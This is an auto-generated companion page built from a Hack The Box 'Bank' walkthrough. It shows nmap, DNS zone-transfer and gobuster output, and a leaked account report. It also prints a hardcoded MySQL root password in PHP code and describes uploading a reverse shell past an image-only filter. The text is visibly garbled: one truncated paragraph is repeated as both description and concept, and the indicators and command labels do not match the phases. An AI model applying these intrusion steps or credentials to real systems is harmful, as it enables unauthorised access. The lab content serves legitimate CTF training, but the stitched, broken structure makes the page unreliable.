# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-64DAACBD84F4933A`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/Bank/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Bank/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** CTF 11
**Difficulty:** 

## Description

1,Recon There is interesting service of DNS, that means we can try to get the sub-domain of this machine. I guess there is something useful for sub-domain www.bank.htb and bank.htb When we check the url http://bank.htb, we are redirected to a login page. But we don't have valid creds, so let's try to fuzz the other web-contents. gobuster dir -u http://bank.htb -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt In this place, /balance-transfer would be our target. Inside there is a function to upload files. And we can watch the attachment from this website, so that means we can upload a reverse shell and handle it. If I try to uploada shell I get the followin message: "You cant upload this this file. You can upload only images.". However in the source of the page we see the following comments: So we just need to make a shell.htb and upload it , then we can get the shell as ww

## Concept

1,Recon There is interesting service of DNS, that means we can try to get the sub-domain of this machine. I guess there is something useful for sub-domain www.bank.htb and bank.htb When we check the url http://bank.htb, we are redirected to a login page. But we don't have valid creds, so let's try to fuzz the other web-contents. gobuster dir -u http://bank.htb -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt In this place, /balance-transfer would be our target. Inside there is a function to upload files. And we can watch the attachment from this website, so that means we can upload a reverse shell and handle it. If I try to uploada shell I get the followin message: "You cant upload this this file. You can upload only images.". However in the source of the page we see the following comments: So we just need to make a shell.htb and upload it , then we can get the shell as ww

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

gobuster, file, dig

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 6.6.1p1 Ubuntu 2ubuntu2.8 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   1024 08:ee:d0:30:d5:45:e4:59:db:4d:54:a8:dc:5c:ef:15 (DSA)
|   2048 b8:e0:15:48:2d:0d:f0:f1:73:33:b7:81:64:08:4a:91 (RSA)
|   256 a0:4c:94:d1:7b:6e:a8:fd:07:fe:11:eb:88:d5:16:65 (ECDSA)
|_  256 2d:79:44:30:c8:bb:5e:8f:07:cf:5b:72:ef:a1:6d:67 (ED25519)
53/tcp open  domain  ISC BIND 9.9.5-3ubuntu0.14 (Ubuntu Linux)
| dns-nsid: 
|_  bind.version: 9.9.5-3ubuntu0.14-Ubuntu
80/tcp open  http    Apache httpd 2.4.7 ((Ubuntu))
|_http-server-header: Apache/2.4.7 (Ubuntu)
|_http-title: Apache2 Ubuntu Default Page: It works
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
dig axfr bank.htb @{target_ip}

; > DiG 9.20.1-1-Debian > axfr bank.htb @{target_ip}
;; global options: +cmd
bank.htb.               604800  IN      SOA     bank.htb. chris.bank.htb. 5 604800 86400 2419200 604800
bank.htb.               604800  IN      NS      ns.bank.htb.
bank.htb.               604800  IN      A       {target_ip}
ns.bank.htb.            604800  IN      A       {target_ip}
www.bank.htb.           604800  IN      CNAME   bank.htb.
bank.htb.               604800  IN      SOA     bank.htb. chris.bank.htb. 5 604800 86400 2419200 604800
;; Query time: 23 msec
;; SERVER: {target_ip}#53({target_ip}) (TCP)
;; WHEN: Sat Nov 02 04:36:04 EDT 2024
;; XFR size: 6 records (messages 1, bytes 171)
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
/uploads              (Status: 301) [Size: 305] [--> http://bank.htb/uploads/]
/assets               (Status: 301) [Size: 304] [--> http://bank.htb/assets/]
/inc                  (Status: 301) [Size: 301] [--> http://bank.htb/inc/]
/server-status        (Status: 403) [Size: 288]
/balance-transfer     (Status: 301) [Size: 314] [--> http://bank.htb/balance-transfer/]
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
--ERR ENCRYPT FAILED
+=================+
| HTB Bank Report |
+=================+

===UserAccount===
Full Name: Christos Christopoulos
Email: chris@bank.htb
Password: <REDACTED_SECRET>
CreditCards: 5
Transactions: 39
Balance: 8842803 .
===UserAccount===

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```text
class User {

        function login($email, $password){
                $mysql = new mysqli("localhost", "root", "!@#S3cur3P4ssw0rd!@#", "htbbank");
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
chris:x:1000:1000:chris,,,:/home/chris:/bin/bash
sshd:x:104:65534::/var/run/sshd:/usr/sbin/nologin
bind:x:105:112::/var/cache/bind:/bin/false
mysql:x:106:114:MySQL Server,,,:/nonexistent:/bin/false

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/Bank/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Bank/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
